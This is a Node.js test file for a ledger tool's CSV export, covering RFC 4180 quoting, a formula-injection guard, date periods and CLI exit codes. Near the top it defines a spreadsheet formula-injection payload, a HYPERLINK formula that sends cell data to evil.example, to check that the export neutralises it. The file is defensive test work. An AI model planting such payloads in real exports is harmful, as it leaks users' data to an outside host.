'use strict';
// CSV export: the command, RFC 4180, the formula guard, the period, and what
// happens to lines that are not rows (LEDGER-CSV-1221, criteria 1 and 2).

process.env.MOLTRUST_NO_AUTO_REGISTER = '1';

const assert = require('node:assert/strict');
const { spawnSync } = require('node:child_process');
const fs = require('node:fs');
const path = require('node:path');
const test = require('node:test');

const { ledger, FIELDS } = require('..');
const { csvCell, csvRow, parsePeriod } = require('../export');
const { startApp, request, tmpdir, settle } = require('./helpers');
const { parseCsv } = require('./csv');
const f = require('./fixtures');

const CLI = path.join(__dirname, '..', 'cli.js');
const HYPERLINK = '=HYPERLINK("http://evil.example/?d="&A1,"open")';

function cli(args, env) {
  const r = spawnSync(process.execPath, [CLI, ...args], {
    encoding: 'utf8', env: Object.assign({}, process.env, { MOLTRUST_LEDGER: '' }, env),
  });
  return { code: r.status, out: r.stdout, err: r.stderr };
}

function row(over) {
  const r = {};
  for (const k of FIELDS) r[k] = null;
  return Object.assign(r, {
    v: 1, ts: '2026-12-21T10:00:00.000Z', id: '01', method: 'GET', path: '/', status: 200,
    ms: 1.5, ua: 'curl/8', id_level: 'anonymous', decision: 'pass', mode: 'log', site: 's',
  }, over);
}

function writeLedger(rows) {
  const file = path.join(tmpdir(), 'ledger.ndjson');
  fs.writeFileSync(file, rows.map((r) => `${typeof r === 'string' ? r : JSON.stringify(r)}\n`).join(''));
  return file;
}

function table(text) {
  const [header, ...records] = parseCsv(text);
  assert.deepEqual(header, FIELDS, 'header is the field names of the schema');
  return records.map((rec) => {
    assert.equal(rec.length, FIELDS.length);
    return Object.fromEntries(rec.map((v, i) => [FIELDS[i], v]));
  });
}

test('a User-Agent =HYPERLINK(...) sent to the app is text in the CSV, from both sinks', async () => {
  const dir = tmpdir();
  const files = [path.join(dir, 'ledger.ndjson'), path.join(dir, 'ledger.db')];
  const mw = ledger({ sink: files, site: 'shop', jwks: f.JWKS, now: () => f.NOW_MS });
  const app = await startApp(mw);
  try {
    await request(app.port, 'GET', '/api/orders', { 'user-agent': HYPERLINK });
    await request(app.port, 'GET', '/api/orders?q=1', f.moltrustHeaders('GET', '/api/orders'));
    await settle();
    await mw.close();
  } finally {
    await app.close();
  }
  const day = new Date(f.NOW_MS).toISOString().slice(0, 10);
  const [ndjson, sqlite] = files.map((ledgerPath) => {
    const r = cli(['export', '--from', day, '--to', day, '--format', 'csv', '--ledger', ledgerPath]);
    assert.equal(r.code, 0, r.err);
    // Node 22 puts its ExperimentalWarning for node:sqlite on stderr first.
    assert.match(r.err, /^2 rows exported$/m);
    return r.out;
  });
  const rows = table(ndjson);
  assert.equal(rows[0].ua, `'${HYPERLINK}`);
  assert.equal(rows[1].id_level, 'moltrust');
  assert.ok(rows.every((r) => Object.values(r).every((c) => !c.startsWith('='))));
  assert.equal(sqlite, ndjson, 'the same calls in two sinks give the same export');
});

test('formula guard: = + - @ tab CR at the start of a cell, and only there', () => {
  assert.equal(csvCell('=1+1'), "'=1+1");
  assert.equal(csvCell('+1'), "'+1");
  assert.equal(csvCell('-1'), "'-1");
  assert.equal(csvCell('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(csvCell('\t=1'), "'\t=1");
  assert.equal(csvCell('\r=1'), '"\'\r=1"');
  // Silence probe: ordinary values with these characters further in.
  for (const v of ['Mozilla/5.0 (x=y; +http://a.example) -@', "'=1", 'a=1', '']) {
    assert.equal(csvCell(v), v);
  }
});

test('RFC 4180: hostile values in text fields survive the round trip', () => {
  const values = ['a,b', 'say "hi"', '"', '""', 'line\r\nbreak', 'lone\nLF', 'lone\rCR', ',', ' lead',
    'Zürich 東京   🙂', '","=1+1', 'a"\r\nb,=1', '=a,"b"\r\n'];
  for (const v of values) {
    const [rec, ...more] = parseCsv(csvRow(row({ ua: v, path: v, site: v, credential_types: [v] })));
    assert.equal(more.length, 0, 'one row, one record');
    const got = Object.fromEntries(rec.map((c, i) => [FIELDS[i], c]));
    const want = v.startsWith('=') ? `'${v}` : v;
    assert.equal(got.ua, want);
    assert.equal(got.path, want);
    assert.equal(got.site, want, 'the last field too');
    assert.equal(got.credential_types, JSON.stringify([v]));
    assert.equal(got.did, '', 'null is an empty cell');
    assert.equal(got.ms, '1.5');
  }
});

test('period: dates cover whole UTC days, a timestamp as --to is excluded', () => {
  const stamps = ['2026-12-19T23:59:59.999Z', '2026-12-20T00:00:00.000Z', '2026-12-21T23:59:59.999Z',
    '2026-12-22T00:00:00.000Z'];
  const file = writeLedger(stamps.map((ts, i) => row({ ts, id: String(i) })));
  const ids = (from, to) => {
    const r = cli(['export', '--from', from, '--to', to, '--ledger', file]);
    assert.equal(r.code, 0, r.err);
    return table(r.out).map((x) => x.id).join('');
  };
  assert.equal(ids('2026-12-20', '2026-12-21'), '12');
  assert.equal(ids('2026-12-20T00:00:00Z', '2026-12-21T23:59:59.999Z'), '1');
  assert.equal(ids('2026-12-20T01:00:00+01:00', '2026-12-22T00:00:00.001Z'), '123');
  assert.equal(ids('2025-01-01', '2025-01-02'), '', 'an empty period is a header only');
  for (const bad of ['yesterday', '2026-02-30', '2026-12-21T10:00:00', '21.12.2026', '2026-13-01',
    '2026-12-21T25:00:00Z']) {
    assert.throws(() => parsePeriod(bad, '2027-12-31'), /from: expected/, bad);
  }
  assert.throws(() => parsePeriod('2026-12-22', '2026-12-20'), /before/);
});

test('lines that are not rows are counted, named and change the exit code', () => {
  const file = writeLedger([
    row({ id: 'a' }), '{"v":1,"ts":"2026-12-2', row({ id: 'b', v: 2 }), 'null',
    row({ id: 'c', ts: 'soon' }), row({ id: 'd' }),
  ]);
  const r = cli(['export', '--from', '2026-12-21', '--to', '2026-12-21', '--ledger', file]);
  assert.equal(r.code, 3);
  assert.deepEqual(table(r.out).map((x) => x.id), ['a', 'd']);
  assert.match(r.err, /4 lines are not readable rows/);
  assert.match(r.err, /ledger\.ndjson:2\n/);
});

test('--out writes a new file and never overwrites one', () => {
  const file = writeLedger([row()]);
  const before = fs.readFileSync(file, 'utf8');
  const args = ['export', '--from', '2026-12-21', '--to', '2026-12-21', '--ledger', file, '--out'];
  const out = path.join(path.dirname(file), 'out.csv');
  assert.equal(cli([...args, out]).code, 0);
  const csv = fs.readFileSync(out, 'utf8');
  assert.equal(table(csv).length, 1);
  assert.equal(cli([...args, out]).code, 1, 'the second run refuses');
  assert.equal(fs.readFileSync(out, 'utf8'), csv);
  assert.equal(cli([...args, file]).code, 1);
  assert.equal(fs.readFileSync(file, 'utf8'), before, 'the ledger is untouched');
});

test('a failed export leaves no file behind', () => {
  const dir = tmpdir();
  const out = path.join(dir, 'out.csv');
  const r = cli(['export', '--from', '2026-12-21', '--to', '2026-12-21', '--ledger',
    path.join(dir, 'none.ndjson'), '--out', out]);
  assert.equal(r.code, 1);
  assert.match(r.err, /no ledger at/);
  assert.equal(fs.existsSync(out), false);
});

test('usage errors exit with 2; the ledger may come from the environment', () => {
  const file = writeLedger([row()]);
  const period = ['--from', '2026-12-21', '--to', '2026-12-21'];
  assert.equal(cli(['export', '--ledger', file]).code, 2);
  assert.equal(cli(['export', ...period]).code, 2);
  assert.equal(cli(['export', ...period, '--ledger', file, '--format', 'xls']).code, 2);
  assert.equal(cli(['export', ...period, '--ledger', file, '--frmo', 'x']).code, 2);
  assert.equal(cli(['exprot']).code, 2);
  assert.equal(cli([]).code, 2);
  assert.equal(cli(['--help']).code, 0);
  assert.equal(cli(['export', ...period, '--format', 'csv'], { MOLTRUST_LEDGER: file }).code, 0);
});
